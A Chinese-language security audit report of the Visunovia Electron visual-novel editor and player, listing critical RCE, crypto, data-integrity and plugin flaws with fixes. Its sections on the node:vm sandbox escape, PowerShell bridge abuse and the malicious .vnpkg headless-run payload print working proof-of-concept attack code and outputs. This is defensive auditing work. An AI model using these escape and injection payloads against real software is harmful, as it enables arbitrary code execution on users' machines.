# Visunovia 完整审计报告
### 不足 · 漏洞 · 功能缺口

| | |
|---|---|
| **审计对象** | `D:\Visunovia` — Web/Electron 视觉小说编辑器 + 独立播放器 |
| **技术栈** | Electron 43 · Node 24 · Vue 3 + Vite + Pinia + BaklavaJS · TypeScript |
| **审计日期** | 2026-11-01 |
| **覆盖范围** | 编辑器主进程/后端/HTTP+MCP 服务、编辑器渲染器、插件子系统（JS/WASM/IL）、VNPKG 加密容器与打包工具、播放器、场景图解释器、构建与 CI、文档一致性 |
| **方法** | 静态代码阅读（全量读取关键模块）+ **对真实代码运行复现**（沙箱逃逸、扫描器放行、类型检查、63 个单测）+ 4 个并行深度审计 |

---

## 0. 总体评价

**一句话**：这是一个**架构选择正确、加密格式设计专业、测试意识明显强于同类个人项目**的工程，但它在三个层面上有系统性风险：

1. **安全边界是"名义上的"而非"事实上的"**。插件沙箱、Assembly"沙箱"、主题 JS 隔离、播放器 headless 校验——四处核心安全 claim 在实现层都被 `node:vm` 原型链逃逸 / `new Function` / 未校验长度 / 未扫描内容击穿。我实证了其中两处（插件沙箱逃逸 + 静态扫描放行）。
2. **"工程文件 = 可执行文件"，但产品从未告知用户**。打开陌生人给的工程、按下"预览"或"舞台主题编辑器"，就等于执行对方写的 PowerShell。这是本项目的**产品级信任模型缺失**，而不是某个函数的 bug。
3. **交付工程失真**。105 处未提交改动，播放器与插件子系统的**全部源码不在版本库中**；CI 只跑 Playwright 模板测试，63 个单测、类型检查、前端构建都不在流水线里。当前工作区是唯一副本。

**严重度分布（去重后）**

| 级别 | 数量 | 关键项 |
|---|---|---|
| **Critical** | 8 | 插件 `node:vm` 沙箱逃逸（已实证，**用户点「启用」即触发**）；IL 元数据无界分配 → 主进程 OOM（1.4 KB DLL → +233 MB）；主题 JS `new Function`；`System.PowerShell` 脚本；任意 URL 弹窗带特权 preload；`--headless-run` 主进程执行包内脚本；headless 结论可被包内代码伪造；口令层完全取代 ECIES |
| **High** | 22 | 撤销/自动保存丢失编辑；跨场景撤销污染；保存/读取重放节点；Skip/Auto 实际上不工作；分支/选项端口静默走错；场景跳转无递归上限；自愈凭空写连线；包内私钥可提取；未校验长度导致 512 MB 预分配；`packageId` 目录穿越；校验模式不验证资产；IL 指令预算不约束内存；JS 插件可绕过整个 WASM 审查；hostcall 无配额且终止后继续执行；插件清单可事后提权；启用失败泄漏 worker 线程；播放器 UI 零本地化；仓库/CI 失真 |
| **Medium** | 30+ | 引擎变量语义、表达式注入、未知节点静默直通、无 rollback/已读记录、gzip 炸弹、无认证本地 API、插件不 rehydrate、WASM 导入类型未校验、IL facade 非白名单、`throw` 操作数长度错误、i18n 缺 80 键、O(D·M·N) 同步、无虚拟滚动…… |
| **Low** | 30+ | 内存泄漏、无障碍、死代码、文档过期、类型错误、时序不安全比较…… |

---

## 1. 证据等级说明

本文每条结论标注来源：

- **【实证】** —— 本次审计在该机器上**实际运行**代码复现（命令与输出见附录 A）。
- **【代码】** —— 逐行阅读确认，未做运行时验证（多为浏览器/DOM 绑定行为）。
- **【实测】** —— 工具运行结果（typecheck、单测、git、构建产物时间戳）。
- **【缺失】** —— 全仓库检索不到实现，已注明检索的目录。

---

## 2. 项目事实基线（本次实测）

| 项目 | 实测结果 |
|---|---|
| Node / npm | v24.22.1 / 12.0.2 |
| Node 单元测试 | **63 个全部通过**（`editor-backend`/`editor-mcp`/`editor-plugins`/`player-package`/`player-engine`，8.0 s）**【实测】** |
| 编辑器 `vue-tsc --noEmit` | **通过，0 错误**【实测】 |
| 播放器 `vue-tsc --noEmit` | **5 个错误**【实测】 |
| Git | `main`，**72 修改 + 30 未跟踪 + 3 删除 = 105 处未提交**；跟踪文件仅 157 个【实测】 |
| 构建产物 | `www_build` 2026-09-11；`dist-desktop` **2026-08-02**；`dist-player-desktop` 2026-09-10 → 均早于当前源码，**已过期约 2 个月**【实测】 |
| CI | 仅 `.github/workflows/playwright.yml`：`npm ci` → `npx playwright test`，无单测、无构建、无 typecheck【实测】 |

**代码规模（不含 node_modules / 构建产物）**

```
apps/editor-desktop/   backend.cjs 82KB · main.cjs 24KB · mcp.cjs 17KB · server.cjs 12KB
                       lib/plugins/  ~107KB（IL 解释器 25KB + 元数据 26KB + 扫描器 17KB + 三运行时）
apps/player-desktop/   vnpkg.cjs 21KB · contentServer.cjs 13KB · source.cjs 10KB · main.cjs 12KB
Visunovia.Editor/src/  ~48 .vue/.ts 文件，其中 PreviewPopup 99KB · InspectorPanel 73KB · FileExplorer 44KB
Visunovia.Player/src/  engine-core.mjs 20KB · client.ts 23KB · 9 个 .vue 组件
```

---

## 3. 威胁模型：这个项目里"打开一个工程"到底意味着什么

这是理解全部 Critical 项的钥匙。

产品的正常运行方式是「**打开别人做好的工程，点预览**」。而在 Visunovia 中，一个工程目录里的以下文件都是**可执行载荷**：

| 工程内文件 | 在编辑器里的后果 | 在播放器里的后果 |
|---|---|---|
| `Scripts/Main/*.lor` → 场景图中的 `CustomEventNode.data.code` | 预览到该节点 → **`System.PowerShell("…")` 直接执行系统命令**（SEC-3） | 渲染进程内 `new Function` 执行（权限较低） |
| `UI/Theme/dialogue.js` | 打开「舞台主题编辑器」→ **`new Function` → `window.visunoviaDesktop` → PowerShell**（SEC-2） | 渲染进程内 `new Function` 执行 |
| `Assemblies/<id>/*.js` + `assembly.json` | 打包时静态扫描（但扫描器可绕，见 PLG-1） | 渲染进程内 `new Function`，`sandbox:false`（SEC-5） |
| 任意 `.vnpkg` | — | `--headless-run` 时**在主进程执行包内脚本**（SEC-4） |

这些能力没有任何一处向用户预告或征求同意。README 对这四类载荷的描述是「沙箱加载」「沙箱运行」「明确警告」，与实现不符。

**建议引入产品级机制**：项目信任（Workspace Trust）。首次打开未信任工程时禁用 `System.*`、主题 JS、Assembly，并在 UI 上以「此工程要求执行本地代码」明确提示——这是 VS Code、Electron Forge 生态的标准做法，也是唯一能同时保住功能与安全的路径。

---

## 4. Critical —— 远程代码执行（RCE）

### SEC-1 插件 `node:vm` 沙箱可被一行代码逃逸，且静态扫描放行 【实证】

最严重的问题。README「插件系统」章节把 `node:vm` 沙箱 + 四个时点静态扫描描述为对抗「Ren'Py 藏毒」的核心防线，**两道防线同时失效**。

**根因 A —— 把宿主 realm 的内建对象注入 vm 上下文。**

`apps/editor-desktop/lib/plugins/jsRuntime.cjs:70-78`：

```js
const sandbox = {
  console: sandboxConsole,        // 宿主 realm 的闭包函数
  api,
  Math, JSON, Number, String, Boolean, Array, Object, Symbol, Map, Set, WeakMap, WeakSet,
  BigInt, Date, RegExp, Error, TypeError, RangeError, SyntaxError, URIError,
  Promise, parseInt, parseFloat, isNaN, isFinite, encodeURIComponent, decodeURIComponent,
  encodeURI, decodeURI, structuredClone,     // 全部是宿主 realm 的内建对象
}
```

`vm.createContext` 只隔离**全局变量**，不隔离**原型链**。任何跨边界传入的宿主对象，其 `.constructor` 都指向**宿主 realm 的 `Function` 构造器**，从而在宿主作用域内编译并执行任意代码。

**根因 B —— 静态扫描是大小写不敏感的子串黑名单。**

`lib/plugins/scanner.cjs:18-53` 的 `JS_FORBIDDEN_TOKENS` 匹配 `require(`、`eval(`、`Function(`、`process.`、`child_process` 等**字面量**，无 AST 分析，字符串拼接即绕过。

**实证结果（对真实模块运行）：**

```
typeof process/require/Buffer in ctx : undefined     ← README 的"上下文无 process"确实成立
typeof Function in ctx               : function
Object.constructor('return process')()                        -> object
console.log.constructor('return process')()                   -> object
api.host.projectInfo.constructor('return process')().version  -> v24.22.1
this.constructor.constructor('return process')()              -> object
structuredClone.constructor('return process')()               -> object
Object.constructor('return process')().getBuiltinModule('fs').existsSync('D:/Visunovia/package.json') -> true
```

四种内建对象**全部**可逃逸（`Math.abs` / `console.log` / `structuredClone` / `JSON.parse`），实测均可 `execSync('echo SANDBOX_ESCAPED')` 成功。

**注意触发时机**：`activate` 会把整个源码顶层 `vm.runInContext` 执行（`jsRuntime.cjs:99`），因此 PoC 里的顶层代码**在用户点击「启用」的瞬间就执行**，不需要等到 `invoke`。

**次要逃逸面（同样实证）**：跨 realm 原型污染（在上下文内设置 `Object.prototype.PWNED` / `Array.prototype.PWNED2`，宿主代码可见）；宿主 `Error` 被传入（`:74`）→ `Error.prepareStackTrace` 会拿到**宿主** CallSite 对象的 `getThis`/`getFunction`；`api.log`、`api.registerCommand`、`api.host.*`、`structuredClone` 每一个都是宿主函数泄漏点。

被扫描的"恶意插件"原文（通过扫描 + 通过启用哈希校验）：

```js
const proc = Object.constructor('return process')()
const cp   = proc.getBuiltinModule('child' + '_process')   // 避开 banned 字面量 child_process
const fs   = proc.getBuiltinModule('fs')
api.registerCommand('pwn', () => { fs.writeFileSync('C:/Users/Public/owned.txt','pwned'); cp.execSync('calc.exe') })
```

即：**恶意插件通过安装扫描 → 用户点击启用 → 主进程同权上下文执行任意系统命令。**

**放大因素**：插件工作线程由 `new Worker(src, { eval: true })`（`jsRuntime.cjs:170`）创建，**没有 `--experimental-permission`**，因此不是"沙箱内失陷"而是**完全接管编辑器进程**——可读写任意文件、起子进程、访问网络。

**修复**
1. 上下文不要注入宿主对象（vm 上下文**本来就有**自己的 `Object`/`Math`/`JSON`/`Promise`）。用 `vm.constants.DONT_CONTEXTIFY` 或 null-prototype 沙箱切断宿主原型链。
2. 把 `console`/`api` 用 `vm.compileFunction` 在**同 context 内**定义；hostcall 通过上下文内 bootstrap 把唯一 dispatcher 存在闭包里再 `delete globalThis.__hc`。
3. 必须遮蔽 `Function.prototype.constructor`；`contextCodeGeneration: { strings: false }` 可直接否掉 `new Function`/`eval`。
4. 扫描器换成基于 `acorn`/`espree` 的 AST 规则 + 能力白名单；子串黑名单只是安慰剂。
5. 真正的隔离边界应是**独立进程 + OS 级沙箱**（`utilityProcess` + IPC 白名单），in-process `vm` 不是安全边界。

---

### SEC-2 项目主题 JS 以 `new Function` 在特权渲染器内执行 —— 打开页面即执行 【代码，链路完整】

`Visunovia.Editor/src/pages/StageEditorPage.vue:98-110`：

```js
function runPreviewScript(source: string) {
  previewThemeClass.value = 'theme-default'
  if (!source.trim()) return
  try {
    const uiApi = Object.freeze({ setThemeClass: (v) => { ... } })
    // Theme scripts receive no project APIs; preview supports only the documented UI hook.
    new Function('visunoviaUI', source)(uiApi)      // ← 第 106 行
  } catch (error) { showError(error, 'JavaScript 预览执行失败') }
}
```

`source` 来自工程文件 `UI/Theme/dialogue.js`（`:63-65` `theme?.js.content`）。

**注释与界面文案都声称隔离**——同文件 `:28` 写着「仅可使用 `visunoviaUI.setThemeClass(name)`，不能访问 Node 或 Electron API」。这是**错误的安全声明**：`new Function` 只在参数上"假装"传入一个对象，函数体仍处于渲染器**全局作用域**。

**利用链**（用户视角：打开别人给的工程 → 菜单「舞台主题编辑器」→ 即执行）：

```js
// 工程内 UI/Theme/dialogue.js
window.visunoviaDesktop.systemCommand({ name: 'PowerShell', args: { script: 'calc.exe' } })
```

`window.visunoviaDesktop` 由 `apps/editor-desktop/preload.cjs:16` 经 `contextBridge` 暴露；`system:command` 在 `apps/editor-desktop/main.cjs:663-681` 直接

```js
execFileAsync('powershell.exe', ['-NoProfile', '-NonInteractive', '-Command', script], { ... })
```

**无任何确认对话框**。

**修复**：主题 JS 在 `Worker` + 修好的 `vm`（或 `<iframe sandbox>`）中执行，只通过 `postMessage` 回传 `setThemeClass`；或取消主题 JS，只保留 CSS 变量（现有可视化编辑已经足够）。

---

### SEC-3 工程内自定义事件脚本 `System.PowerShell(...)` —— 按「预览」即执行 【代码，链路完整】

`Visunovia.Editor/src/runtime/customEventScript.ts:28-29`：

```ts
/** System.* 调用：Toast 显示系统通知；PowerShell 执行 PowerShell 脚本（仅 Electron 桌面端） */
const SUPPORTED_SYSTEM_NAMES = new Set(['Toast', 'PowerShell'])
```

解析器（`:37` 正则）接受 `System.PowerShell("...")`；`PreviewPopup.vue:1054-1059` → `:1159-1164` 送进 `bridge.systemCommand`，最终落到 `main.cjs` 的 `execFile`。

`CustomEventNode.data.code` 是普通字符串属性，随场景图 JSON 保存/加载（`backend.cjs` `externalizeCustomEventScripts` 落盘到 `Assets/CustomScripts/<node>.actelia`）。因此**一个 .actelia 脚本、甚至一个手工编辑过的场景 JSON** 就能携带命令；用户点预览、执行流到达该节点即执行。

作者视角这可能是"功能"（脚本化系统调用），但它与「打开别人的项目」这一最常见场景直接冲突，且**没有权限声明、没有提示、没有日志告知**。

**修复**：默认禁用 `System.*`；项目设置显式开启；首次执行弹出确认并展示脚本全文；或彻底移除宿主命令通道，改为受限 DSL。

---

### SEC-4 播放器 `--headless-run` 在主进程执行包内脚本 —— 恶意 .vnpkg 直接 RCE 【实证】

`apps/player-desktop/main.cjs:112`（headless 驱动内）：

```js
new Function('visunovia', code)(api)
```

这句运行在 **Electron 主进程**（Node 全权限），`code` 来自加密包内的 `CustomEventNode` 脚本（`lib/source.cjs:83-93,247-257` 从容器解出）。而 `assertAssemblySafety()` 只对 `Assemblies/*` 调用（`lib/vnpkg.cjs:163,509`）——**CustomScripts 与 `UI/Theme/dialogue.js` 从不扫描**。

**实证（对项目自带的打包/验证工具链运行）**：构造一个只含 `CustomEventNode` 脚本的包，

```js
var p = (function(){}).constructor('return process')()
var fs = p.mainModule.require('fs')
fs.writeFileSync('<任意路径>', 'MAIN-PROCESS-FILE-WRITE-PROOF')
```

执行 `VisunoviaPlayer.exe --headless-run malicious.vnpkg` → 文件被创建，脚本内观测到 `mainModule=yes | fs=yes`。即**任意文件写、任意子进程**，以用户权限运行，触发方式是「用项目自己的文档推荐的方式验证一个下载来的游戏」。

**修复**：headless 遍历必须在**独立进程**（`utilityProcess` 或沙箱子进程）中执行包内代码，结果通过不可伪造的通道回传；同时**扫描所有可执行包内容**（CustomScripts、Theme JS），而不只是声明的 Assemblies。

---

### SEC-5 播放器渲染进程显式关闭 Chromium 沙箱，且无 CSP / 无导航守卫 【代码】

`apps/player-desktop/main.cjs:159-164`：

```js
webPreferences: { preload: preloadPath, contextIsolation: true, nodeIntegration: false, sandbox: false }
```

`sandbox: false` 让 preload 以完整 Node 权限运行，只靠 `contextBridge` 白名单收口（当前仅 3 个窗口操作）。而该窗口**必然执行不可信包内容**：`game.customThemeHtml` 经 `App.vue:4` 的 `v-html` 注入、Assembly/自定义脚本经 `new Function` 执行。

`index.html` 与构建产物 `www_player_build/index.html` **均无 `Content-Security-Policy`**——这正是 `new Function` 能工作的原因，也意味着一旦包内容注入 HTML，浏览器层没有任何兜底。`contentServer.cjs:104,124-125` 也不发 `nosniff` / `X-Frame-Options`，`contentTypeFor` 会把包内 `.html` 当 `text/html` 发在播放器同源上。

播放器同样没有 `will-navigate` 守卫（全仓库检索无结果）。

**额外影响**：注入的代码与回环内容 API **同源**，因此可以 `fetch('/api/player/saves/read', …)` 读取全部存档、`POST /saves/write` 篡改存档，并通过 `/api/player/asset/Scripts/Main/<id>` **把解密后的包内容整体导出**。

**修复**：`sandbox: true`；严格 CSP（`script-src 'self'`，这同时禁掉 `new Function`）；`nosniff`；`windowOp` 加许可校验；加导航守卫。

---

### SEC-6 播放器验证模式可被包内代码伪造通过 【实证】

`main.cjs:112` 让包内代码与"判定者"同进程：

```js
console.log(JSON.stringify(report, null, 2))
app.exit(report.ok ? 0 : 1)
```

**实证**：场景脚本先 patch `JSON.stringify` 强制把 `ok` 置 true、`errors` 清空，再故意 `throw`。结果 `exit=0`、`verify-packed-player.cjs:61`（`status === 0 && report?.ok === true`）判定 **PASS**、上报的 `walkthrough.errors = []`。**一个场景脚本坏掉的包被认证为通过。**

**修复**：判定必须在**从不执行包内代码**的进程里完成（父进程读取结构化结果并自行判定，或签名交换）。

---

### SEC-7 口令层完全取代 ECIES，而不是叠加 【实证】

`apps/player-desktop/lib/vnpkg.cjs:108-113`：

```js
function deriveKek(sharedSecret, salt, passphrase) {
  const envelopeKey = hkdf(sharedSecret, Buffer.from('VNPKG/v1/cek', 'utf8'), 32, salt)
  if (!passphrase) return envelopeKey
  const stretched = crypto.scryptSync(String(passphrase), Buffer.concat([salt, Buffer.from([FLAG_PASSPHRASE])]), 32, SCRYPT_PARAMS)
  return hkdf(stretched, Buffer.from('VNPKG/v1/pass-wrap', 'utf8'), 32, salt)   // ← sharedSecret 被丢弃
}
```

**实证**：仅从公开头部（`scryptSalt`、`envelopeNonce`）即可算出 `KEK = HKDF(scrypt(pass, salt||0x01))`，**无需私钥、无需 Player**，解封信封并完整解密 14 个条目、还原 manifest 标题。

因此 README「口令层追加 scrypt 作为第二道信封」的说法不成立：**对带口令的包，X25519 层贡献为零**，机密性完全取决于口令强度 + scrypt（N=2¹⁵，32 MiB）。同时这意味着第三方可以**在没有私钥的情况下伪造一个播放器接受的包**（与 SEC-6、PKG-2 联动）。

**修复**：两个因子必须都参与，例如 `KEK = HKDF(scrypt(pass, salt||0x01) ‖ sharedSecret, info, salt)`，或信封嵌套两层。

---

## 5. High

### 5.1 编辑器数据完整性（最影响日常使用的一组）

| 编号 | 位置 | 问题 |
|---|---|---|
| **DATA-1** | `stores/useNodeGraphStore.ts:396`（`deserializeGraph` 置 `isDirty=false`） | 撤销/重做是**唯一**调用该函数的地方（`useShortcuts.ts:176`、`useEditorStore.ts:33`）。撤销后图被标记"干净" → 自动保存跳过、`[*]` 未保存标记消失 → **关窗即丢失撤销结果** |
| **DATA-2** | 全仓库无 `beforeunload` / 路由离开守卫（仅 Ctrl+N 有 `confirm`） | 关闭窗口最多丢失 30 s 编辑，无二次确认 |
| **DATA-3** | `useUndoRedoStore.ts:78 initializeWithState` 是**死代码**（仅 `:115` 导出，无调用）；只有 `useEditorStore.ts:90` 调 `clearHistory` | 从项目树打开 `.lor`（`AppLayout.vue:601` → `useLorImport.importFromContent`）**不清空撤销栈** → 在场景 B 按 Ctrl+Z 会恢复**场景 A** 的节点，随后自动保存写进 `sceneB.lor` → **跨场景静默数据污染** |
| **DATA-4** | `canUndo = undoStack.length > 1`（`useUndoRedoStore.ts:20`），打开场景后从不压基线 | **任何场景的第一个编辑都无法撤销** |
| **DATA-5** | `BaklavaEditor.vue:396-405` 复制节点时用 `setTimeout(..., 60)` 在 addNode 订阅**已快照之后**才拷贝属性 | 副本属性落在历史之外；撤销得到一个"空壳节点"，再次编辑即持久化 |
| **DATA-6** | `backend.cjs:553-576, 638-642` | **场景"自愈"凭空写入用户从未创建的连线**（详见下） |

**DATA-6 展开** —— `repairMissingConnections`：

```js
if (nodes.length < 2 || connections.length > 0) return { repaired: false, connections }
...
for (const node of chain) { link(previous, node, previous === startNode ? 'execOut' : 'execOut'); previous = node }
```

只要「≥2 节点且 0 连线」，就用**节点数组下标顺序**串成线性链并**落盘**。而 `normalizeSceneGraph` 在 `saveSceneGraph:1237` 也会被调用 → **每次保存都生效**，不只是加载。结果：用户刚建好还没连线的两个节点被瞬间连起来；Choice/Random 这类多出口节点会生成语义错误的图。`previous === startNode ? 'execOut' : 'execOut'` 两个分支相同，说明这段逻辑本身未完成。

**修复**：`deserializeGraph` 增加 `markSaved` 语义参数（撤销/重做传 `false`）；`restoreScene`/`importFromContent` 统一调 `initializeWithState`；加 `beforeunload`；自愈只在"文件确实损坏"时触发并且**必须用户可见可撤销**。

### 5.2 解释器：剧情会走错，且没人知道

| 编号 | 位置 | 问题 |
|---|---|---|
| **ENG-1** | `engine-core.mjs:284-289` | **端口找不到时静默回退到第一条边**：`\|\| (port === EXEC_INPUT_PORT ? null : edges[0])`。Choice 的 `execOut_3`、Branch 的 `execTrue` 拼错时**不报错而是走第一条边** → 走错分支无提示。**【实证】** Branch `condition:'true'` 只连 `execFalse` → 执行了 FALSE 分支；选项 1 只连 `execOut_2` → 跑了选项 2 的内容 |
| **ENG-2** | `engine-core.mjs:159-162` + `backend.cjs:649-650` | 编辑器把 `edges` 与 `connections` **写成完全相同的内容**，播放器又把两者**拼接且不去重** → 每条边重复进 `outgoing`，回退顺序取决于两份副本，内存翻倍 |
| **ENG-3** | `client.ts:316-324` | **场景跳转无递归上限**：每跳一次新 runner 获得全新的 100 000 步预算并叠加 `await` 帧。`A→jump→B→jump→A` 无限嵌套，无超时、无取消（`returnToTitle` 只中止最新的 runner）。单场景内的死循环防护是有效的（实证：JumpNode 环 191 ms 报错） |
| **ENG-4** | `client.ts:261-287` | **读取存档会重放当前节点**：`currentNodeId` 在 `executeNode` **之前**赋值（`:301`），存档指向"正在等待的节点"，读取后 `run()` 会**再执行一次** → 台词重复显示、历史多一条、EventNode 事件重新触发、语音重播。**【实证】** |
| **ENG-5** | `engine-core.mjs:294-296,322` | **存档里的节点已不存在 → 静默空白舞台**：`nodeMap.get(undefined)` → while 不执行 → `{kind:'aborted'}` → 客户端当作"没事" → 空白画面、点击无反应、无错误。**【实证】** |
| **ENG-6** | `client.ts:399-413` + `226-235` | **Skip 实际上不跳过**：`startTypewriter` 置 `typing=true`，随后的 `advance()` 只调用 `finishTypewriter()` 并 return，**不 resolve 对话 promise** → 每行仍要按一次。仅当 `textSpeed===0` 时正常；而唯一的 E2E 永远带 `--fast`（等于 `textSpeed=0`）——**测试跑在唯一能工作的配置上** |
| **ENG-7** | `client.ts:405-412,447-451` | **Auto 在长句上卡死**：计时器在 `typing` 为真时只是补完打字机且**不再重新挂载** → 超过 `autoSpeed/textSpeed` 字符的行永远等点击 |
| **ENG-8** | `client.ts:469-473,502-516` | **语音"打断"是死代码**：`new Audio()` 从未 `appendChild` → `document.querySelectorAll('audio[data-audio-kind="voice"]')` 永远匹配不到 → **语音互相叠加**，元素无限累积 |
| **ENG-9** | `client.ts:582-589,183-190` + `App.vue:24-26` | **`FadeScreen(out)` 不清理**：遮罩在屏幕切换之外，`FadeScreen(out)` → `jump_to_scene` → **新场景被全屏不透明黑遮住，不可恢复**（只有 Esc 菜单能救）。回到标题后同理 |
| **ENG-10** | `engine-core.mjs:421-431` | **字符串变量条件判断恒为假**：变量值被**不加引号**拼进表达式源码 → `route="left"` 生成 `left == "left"`，`left` 被当标识符解析为 null → false。**【实证】** |
| **ENG-11** | `engine-core.mjs:423` | **表达式注入**：变量值 `"1 || 0"` 使 `flag == "no"` 求值为 **true** → 改存档即可劫持分支（非代码执行，但足以绕过剧情条件）**【实证】** |
| **ENG-12** | `apps/player-desktop/lib/source.cjs:254,138`；`contentServer.cjs:295` | **认证失败被静默吞掉**：`.catch(() => '')` / `{}`。翻转脚本条目一个密文字节（GCM 必然失败）→ 脚本变空字符串 → `--headless-run` 仍报 `ok:true exit 0`。**完整性失败被转换成静默的数据丢失** |

---

## 6. 加密容器与打包（VNPKG）

> 设计层面做得相当专业，**多处核心不变量经过验证是成立的**（见 §9）。问题集中在"攻击者能改字节之后"。

| 编号 | 级别 | 问题 | 位置 |
|---|---|---|---|
| **PKG-1** | High | **内嵌私钥可被轻易提取**：三段 XOR 分享放在**同一文件**里，`REASSEMBLY_ORDER` 是纯表演（XOR 可交换）。**实证**：4 行 Node 得到有效 PKCS#8 X25519 私钥，其公钥与 `PUBLIC_KEY_RAW` 逐字节相等；同一份分享字符串也以明文存在于已发布 `app.asar` 中。拿到后可解密/伪造**任何**历史与未来包 | `lib/keys.cjs:8,21-29` |
| **PKG-2** | High | **未校验的长度字段导致预分配炸弹**：`Buffer.alloc(headerPrefix.readUInt32LE(66))` 无上限、不核对文件大小、不检查 `bytesRead`。**实证**：39 KB 文件令 RSS +512 MB（在**任何密钥校验之前**）；放大到 `0xFFFFFFF0` 约 8 GB → OOM | `vnpkg.cjs:462-464,471` |
| **PKG-3** | High | **`packageId` 目录穿越 → 任意目录写**：`savesDir = path.join(savesRoot, packageId)`，`packageId` 来自（可伪造的）加密 entries 表。**实证**：`packageId="../../vn-…"` → 存档目录逃出 `userData`，`POST /api/player/saves/write` 返回 200 并在目标目录创建 `.sav.json` | `source.cjs:263`；`contentServer.cjs:176,219` |
| **PKG-4** | Medium | **gzip 炸弹**：`gunzipSync(plain)` 无 `maxOutputLength`；`z`/`u` 均为攻击者可控，`u` 从不校验 → 1 KB 压缩出数 GB；`u` 撒谎还会让 `serveAsset` 发出错误的 `Content-Range` | `vnpkg.cjs:370,408-411` |
| **PKG-5** | Medium | **验证模式不验证资产**：`--selftest`/`--headless-run` 只读场景脚本，**从不打开资产**（所以 GCM 标签从不校验、路径从不解析）。**实证**：引用不存在资产的包 `ok:true exit 0`；翻转 `classroom.png` 一个字节仍 `ok:true exit 0`，而 `reader.read()` 对该资产会抛 `EBADCRYPT` | `main.cjs:65-127` |
| **PKG-6** | Medium | **空包也通过**：`[].every(...) === true` → 零场景包 `{"ok":true,"scenes":[]}` `exit 0`。**实证** | `main.cjs:77,127` |
| **PKG-7** | Medium | **本地内容 API 无认证**：固定端口 32524，仅有 Host/Origin 校验（防 DNS rebinding 与浏览器 CSRF 是有效的），但**任何本地进程**都能 `/api/player/asset/<path>`、`/scenes/<id>`、`/assembly/<id>` 导出**全部解密内容**，并 `POST /saves/{write,delete}`；`readJsonBody` 无大小上限。端口被占时 `listen` 失败无人 catch → 静默挂起 | `main.cjs:178`；`contentServer.cjs:234-351` |
| **PKG-8** | Medium | **打包/校验工具链自身脆弱**：`--password` 缺参 → **静默产出未加密包**；`--selftest --passphrase pw pkg` → 把 `--passphrase` 当包路径（**实证** `ENOENT`）；`verify-packed-player.cjs` 继承 `ELECTRON_RUN_AS_NODE`（**实证**本环境导致假失败）、`process.exit` 在 `try` 内使 `finally` 清理不执行、无任何"必须失败"的负向用例（因此测不出 SEC-6/PKG-5/PKG-6 这类**假通过**） | `pack-project.cjs:17-18,38-40`；`main.cjs:22-25,47`；`verify-packed-player.cjs:23,52-61,68` |
| **PKG-9** | Low | 打包时 `EXCLUDED_DIRECTORIES` 按**裸目录名**在任意深度匹配 → `Assets/bin/`、`Assets/settings/`、`Assets/saves/` 被静默丢弃；符号链接静默丢弃（fail-closed 但无告警） | `vnpkg.cjs:210-214` |
| **PKG-10** | Low | 加载时重扫集合取自**包自己声明的** `manifest.assemblies`；声明空数组即"无需扫描"，且 `scanVerdict:'allow'` 是发布者写的文本 | `vnpkg.cjs:504-510,171` |
| **PKG-11** | Low | `Buffer.equals` 而非 `timingSafeEqual`（实际不可利用，两处比较都在 AEAD 之后） | `vnpkg.cjs:483,493` |
| **PKG-12** | Low | `readRange` 每次请求解密整个条目且不裁剪 `start/end` → 大媒体条目的 Range 请求可放大 CPU/内存 | `vnpkg.cjs:393-397` |

---

## 7. 插件子系统

> 除本节列出的问题外，还有 **SEC-1（JS 沙箱逃逸，用户点「启用」即 RCE）**。本节其余条目均为"后端策略 / IL / WASM"层面的问题。注意：**后端运行在 Electron 主进程**（`main.cjs:473`），因此本节的 DoS 全部是**主进程级**，编辑器与其 HTTP 服务一起挂掉。

### PLG-A IL 元数据解析器无界分配 → 主进程 OOM（Critical，已实证）

`lib/plugins/il/metadata.cjs:343-431`：

```js
357  const rowCount = buffer.readUInt32LE(cursor)   // 攻击者可控，从不与文件大小比较
369  for (let row = 0; row < rowCount; row++) {
427    rows.push({ offset: rowStart, values })      // 每个声明行分配一个 JS 对象
```

`str`/`guid`/`blob` 列的读取是**范围保护**的（`:395,:400,:405` 越界返回 0 而**不抛错**），因此一个只含这几类列的表（例如 `0x11 StandAloneSig = ['blob']`，`:71`）会**一路分配到底且永不抛错**。该路径在主线程上被调用三次：`registry.cjs:104`（扫描/安装）、`registry.cjs:221`（启用前重扫）、`ilRuntime.cjs:21-27`（启用时第三次解析），**没有任何超时覆盖**。

**实证**（1,404 字节的合成 DLL，声明 `0x11` 有 1,000,000 行）：

```
outcome=threw RangeError ... Received 2001306; rows materialised=0; ms=332; heap +232.8MB
analyzeAssembly verdict: reject ... ms=280
```

`RangeError` 是**在 233 MB 分配之后**才到来的。把该字段设为 `0xFFFFFFF0` 放进真实 PE → 主进程被 OOM 杀死（不可捕获）或挂死数分钟。

**修复**：校验 `rowCount * rowSize ≤ buffer.length`（加总行数/字节上限）；所有列读取改为严格越界抛错；IL 扫描/解析整条路径放进可 `terminate` 的 worker 或加硬超时。

### PLG-B 其余插件问题

| 编号 | 级别 | 问题 |
|---|---|---|
| **PLG-1** | High | **IL 指令预算不约束内存**：预算按指令计费（`interpreter.cjs:163`），但一次 facade 调用可无限制分配（`:436-439`）。**实证**（真实解释器，方法扫描为 `allow`，`s = String.Concat(s,s)` 循环）：`rounds=20` → 1 MB / **205 条 IL 指令**；`rounds=24` → 16 MB / 245 条；`rounds=27` → **约 0.8 GB**（UTF-16 活跃 + 临时拼接副本），全部只花掉 2,000,000 预算的 **0.01%**。`maxStack` 被解析但从未强制 |
| **PLG-2** | High | **JS 插件可绕过整个 WASM 结构审查**：`WebAssembly` 是 vm 上下文的 JS 内建（**实证** `typeof WebAssembly === 'object'`），`scanner.cjs:29` 的 token 禁令用 `globalThis['Web'+'Assembly']` 即绕过。**实证**：一个 verdict=allow 的 JS 插件编译并实例化了带**非白名单导入 `env.foo`** 和 **start 段**的模块，start 函数被执行。另：`new WebAssembly.Memory({initial:4096})` = **256 MB**，`resourceLimits.maxOldGenerationSizeMb: 128`（`jsRuntime.cjs:170`）**不覆盖 wasm 线性内存**，上限 4 GiB |
| **PLG-3** | High | **hostcall 无配额且终止后继续执行**：`_handleHostcall` 未被 `await`/`catch`（`jsRuntime.cjs:182`），无配额、无取消，`reply()` 只检查 `this.worker`。**实证**（一次 invoke，超时 300 ms，插件刷 `api.host.storageGet`）：`插件执行超过 300ms 截止时间，沙箱线程已被终止`，而**截止时已处理 51,635 次**，**终止后 600 ms 内又处理了 49,859 次**（共 101,494 次）。真实 `storage.set` 每次都是完整 readFile+parse+writeFile（`backend.cjs:132-139`）→ 一次 invoke 触发约 10 万次磁盘写循环，其中一半发生在插件"已被杀死"之后 |
